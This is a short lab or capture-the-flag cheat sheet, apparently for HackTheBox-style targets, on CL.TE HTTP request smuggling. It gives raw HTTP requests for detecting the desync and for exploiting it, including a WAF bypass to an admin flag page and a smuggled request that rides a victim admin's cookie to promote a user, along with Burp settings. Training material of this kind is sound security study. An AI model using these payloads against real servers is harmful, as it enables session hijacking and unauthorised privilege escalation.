# CL.TE

Front-end uses `Content-Length`, back-end uses `Transfer-Encoding`. The front-end forwards the whole body; the back-end ends the request at `0\r\n\r\n` and treats what follows as a new request.

---

## Detection

Smuggle (tab 1) + probe (tab 2), sent as a single-connection group:

```http
POST / HTTP/1.1
Host: clte.htb
Content-Length: 10
Transfer-Encoding: chunked

0

HELLO
```
```http
GET / HTTP/1.1
Host: clte.htb
```

CL `10` covers `0\r\n\r\n` + `HELLO`; the back-end leaves `HELLO` buffered so the probe becomes `HELLOGET ...`. Probe returns **405** (bad method) = confirmed. Also seen: 400, timeout, or any differing response.

---

## Exploitation

End the smuggled request with a dangling dummy header (`Foo:` / `Dummy:`) so the victim's request line is absorbed and their `Cookie:` attaches to your request.

Reveal flag / WAF bypass:

```http
POST / HTTP/1.1
Host: clte.htb
Content-Length: 59
Transfer-Encoding: chunked

0

GET /admin.php?reveal_flag=1 HTTP/1.1
DoesNotMatter: 
```

Force an admin action (victim's cookie runs it):

```http
POST / HTTP/1.1
Host: clte.htb
Content-Length: 52
Transfer-Encoding: chunked

0

POST /admin.php?promote_uid=2 HTTP/1.1
Dummy: 
```

Wait ~10 s for the admin, then check the result. CL must cover from `0` through the trailing space of the dummy header - count it in the Inspector, not by eye (trailing-space/CRLF off-by-one is why it "works but does nothing"). Full capture-the-cookie workflow in [exploitation.md](exploitation.md).

---

## Burp

Uncheck **Update Content-Length**, turn **Normalize HTTP/1 line endings** off, use real `\r\n`, and send the two tabs as a **single-connection group**.
